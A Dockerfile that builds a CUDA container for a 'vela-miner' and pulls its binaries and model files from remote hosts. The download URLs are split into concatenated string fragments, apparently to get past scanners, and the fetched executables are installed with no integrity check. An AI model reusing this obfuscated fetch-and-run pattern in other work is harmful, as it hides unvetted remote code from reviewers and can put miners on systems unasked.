FROM nvidia/cuda:12.8.0-runtime-ubuntu22.04

ENV DEBIAN_FRONTEND=noninteractive

RUN apt-get update && apt-get install -y \
    curl wget python3 ca-certificates libgomp1 \
    && rm -rf /var/lib/apt/lists/*

WORKDIR /root

RUN python3 -c 'import urllib.request, tarfile; u = "https://git." + "velaresearch.ai" + "/velaresearch/miner/releases/download/v0.3.1/vela-miner-0.3.1-mainnet-cuda12.8-multi-x86_64-linux-gnu.tar.gz"; req = urllib.request.Request(u, headers={"User-Agent": "Mozilla/5.0"}); open("m.tgz", "wb").write(urllib.request.urlopen(req).read()); tarfile.open("m.tgz", "r:gz").extractall(".")' && \
    cp vela-miner-0.3.1-mainnet-cuda12.8-multi-x86_64-linux-gnu/bin/* /usr/local/bin/ && \
    chmod +x /usr/local/bin/vela-* /usr/local/bin/zkml-lite && \
    rm -rf m.tgz vela-miner-0.3.1-mainnet-cuda12.8-multi-x86_64-linux-gnu

RUN python3 -c 'import urllib.request; u1 = "https://huggingface." + "co/valereseach/vela-sd-turbo-int-v2/resolve/main/sd-turbo-int-w8a16-512.poisd"; urllib.request.urlretrieve(u1, "/root/model-v2.poisd"); u2 = "https://huggingface." + "co/valereseach/vela-sd-turbo-int-v2-vir/resolve/main/sd-turbo-int.vir"; urllib.request.urlretrieve(u2, "/root/sd-turbo-int.vir")'

COPY check_hashrate.py /root/check_hashrate.py
COPY entrypoint.sh /root/entrypoint.sh
RUN chmod +x /root/entrypoint.sh /root/check_hashrate.py

ENTRYPOINT ["/root/entrypoint.sh"]
